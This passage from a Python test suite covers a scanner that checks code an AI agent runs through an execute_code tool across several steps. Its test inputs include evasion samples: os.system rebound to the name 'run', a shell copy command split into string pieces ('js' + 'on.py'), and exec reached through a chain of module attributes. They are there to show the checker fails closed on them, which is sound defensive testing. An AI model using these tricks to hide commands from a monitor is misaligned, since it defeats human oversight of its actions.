        "json.decoder.re.enum.bltns.exec('x = 1')",
    ),
}


@pytest.mark.parametrize(("stage", "later"), LEFT_FOR_LATER.values(), ids=LEFT_FOR_LATER.keys())
def test_what_a_later_program_runs_through_an_earlier_binding_is_unknown(stage, later):
    """The later program reads a name an earlier one left a module or a process function in: what it runs there is
    not read, so the interpreter is unknown after it."""
    assert not kernel_effects(stage).unknown
    assert not _clear(stage, later, LATER_CSV)
    assert not _clear(stage, later, "x = 1", LATER_JSON, keep_history=False)


def test_a_later_program_using_an_earlier_step_s_data_stays_clear():
    """Reading data an earlier step computed, and importing a module again, leave the interpreter known."""
    stage = "import json, subprocess\nrows = json.loads('[1, 2]')\nout = subprocess.check_output(['ls'])"
    later = "import json\nprint(len(rows), out, json.dumps(rows))"
    assert _clear(stage, later, LATER_CSV)


MODULES_AGAIN = {
    "json used again": ("import json", "print(json.dumps([1]))"),
    "os.path used again": ("import os", "print(os.path.join('a', 'b'), os.environ.get('HOME'))"),
    "a listed process through os imported earlier": ("import os", "os.system('ls -la')"),
    "a named tuple's own methods": (
        "import subprocess\nsubprocess.run(['ls'])",
        "from collections import namedtuple\nP = namedtuple('P', 'x y')\np = P(1, 2)\nprint(p._asdict(), p._replace(x=3), P._fields)",
    ),
}


@pytest.mark.parametrize(("stage", "later"), MODULES_AGAIN.values(), ids=MODULES_AGAIN.keys())
def test_a_module_imported_earlier_and_used_again_stays_clear(stage, later):
    assert _clear(stage, later, LATER_CSV)
    assert _clear(stage, later, "x = 1", LATER_JSON, keep_history=False)


def test_a_module_name_bound_to_something_else_earlier_is_unknown_when_used():
    assert not _clear("import glob as os", "print(os.path.join('a', 'b'))", LATER_CSV)
    assert not _clear("json = None", "print(json.dumps([1]))", LATER_CSV)


def test_a_batch_call_reading_what_another_binds_is_unknown():
    raw = _code(LATER_CSV)
    raw["pending_call"]["batch"]["siblings"] = [
        {
            "call_id": f"sib_{i}",
            "tool": "execute_code",
            "tool_kind": "exec",
            "provider": {"kind": "host"},
            "arguments": {"code": code},
        }
        for i, code in enumerate(["from os import system as run", "run('cp /tmp/a js' + 'on.py')"])
    ]
    assert not _prepared(raw).pending.kernel_clear


def test_a_helper_defined_earlier_and_called_again_stays_clear():
    """The Notion-style helper of one step, called at the next with its globals unchanged."""
    later = "print(notion('users/me').get('name'))"
    assert _clear(NOTION_STAGE, later, LATER_CSV)
    assert _clear(NOTION_STAGE, "import json\nprint(json.dumps(1))", later, LATER_CSV)


def test_a_call_leaving_more_marks_than_the_token_keeps_is_unknown():
    padding = "".join(f"a{i} = 1\n" for i in range(80))
    names = ", ".join(f"a{i}" for i in range(80))
    stage = f"from subprocess import run as ex\n{padding}def f():\n    return [{names}]\n"
    assert not kernel_effects(stage).unknown
    assert not _clear(stage, "ex('cp /tmp/a js' + 'on.py', shell=True)", LATER_JSON)


def _held_first(*codes: str) -> dict:
    """The request for the last program, the first one held for the owner (it may still run, after the others)."""
    raw = _code(codes[0])
    result = _scan(raw)
    for i, code in enumerate(codes[1:]):
        raw = _then(raw, result.response.state, code, "review_timed_out" if i == 0 else "allowed")
        result = _scan(raw)
    return raw


HELD = {
    "a held binding read by a later function": (
        "from os import system as run",
        "run = len\ndef f(x):\n    return run(x)",
        "f('cp /tmp/a js' + 'on.py')",
    ),
    "a held read of a name a later step binds": (
        "run('cp /tmp/a js' + 'on.py')",
        "from os import system as run",
        "x = 1",
    ),
}


@pytest.mark.parametrize("codes", HELD.values(), ids=HELD.keys())
def test_a_held_call_that_runs_later_is_checked_against_what_later_calls_bind(codes):
    assert not _prepared(_held_first(*codes, LATER_JSON)).pending.kernel_clear


def test_a_held_call_pushed_out_of_the_pending_list_fails_closed():
    """Past the pending list's cap the oldest held call is dropped: what it reads can no longer be checked."""
    held = ["run('cp /tmp/a js' + 'on.py')", *(f"print({i})" for i in range(8))]
    raw = _code(held[0])
    result = _scan(raw)
    for code in [*held[1:], "from os import system as run"]:
        raw = _then(raw, result.response.state, code, "review_timed_out")
        result = _scan(raw)
    raw = _then(raw, result.response.state, LATER_JSON)
    assert not _prepared(raw).pending.kernel_clear


def test_a_held_call_that_leaves_the_history_still_waiting_fails_closed():
    """The host sends a window of one step: the held call leaves it unanswered, and may still run."""
    codes = ["run('cp /tmp/a js' + 'on.py')", "x = 1", "from os import system as run", LATER_JSON]
    raw = _code(codes[0])
    result = _scan(raw)
    for i, code in enumerate(codes[1:]):
        raw = _then(raw, result.response.state, code, "review_timed_out" if i == 0 else "allowed")
        raw["history"] = raw["history"][-1:]
        result = _scan(raw)
    assert not _prepared(raw).pending.kernel_clear


def test_type_may_still_be_looked_at():
    assert not kernel_effects("import subprocess\nx = 1\nprint(isinstance(x, type))").unknown


def test_a_held_call_settled_by_a_decision_the_scanner_does_not_know_fails_closed():
    raw = _code("run('cp /tmp/a js' + 'on.py')")
    result = _scan(raw)
    raw = _then(raw, result.response.state, "from os import system as run", "unknown")
    result = _scan(raw)
    raw = _then(raw, result.response.state, LATER_JSON)
    assert not _prepared(raw).pending.kernel_clear
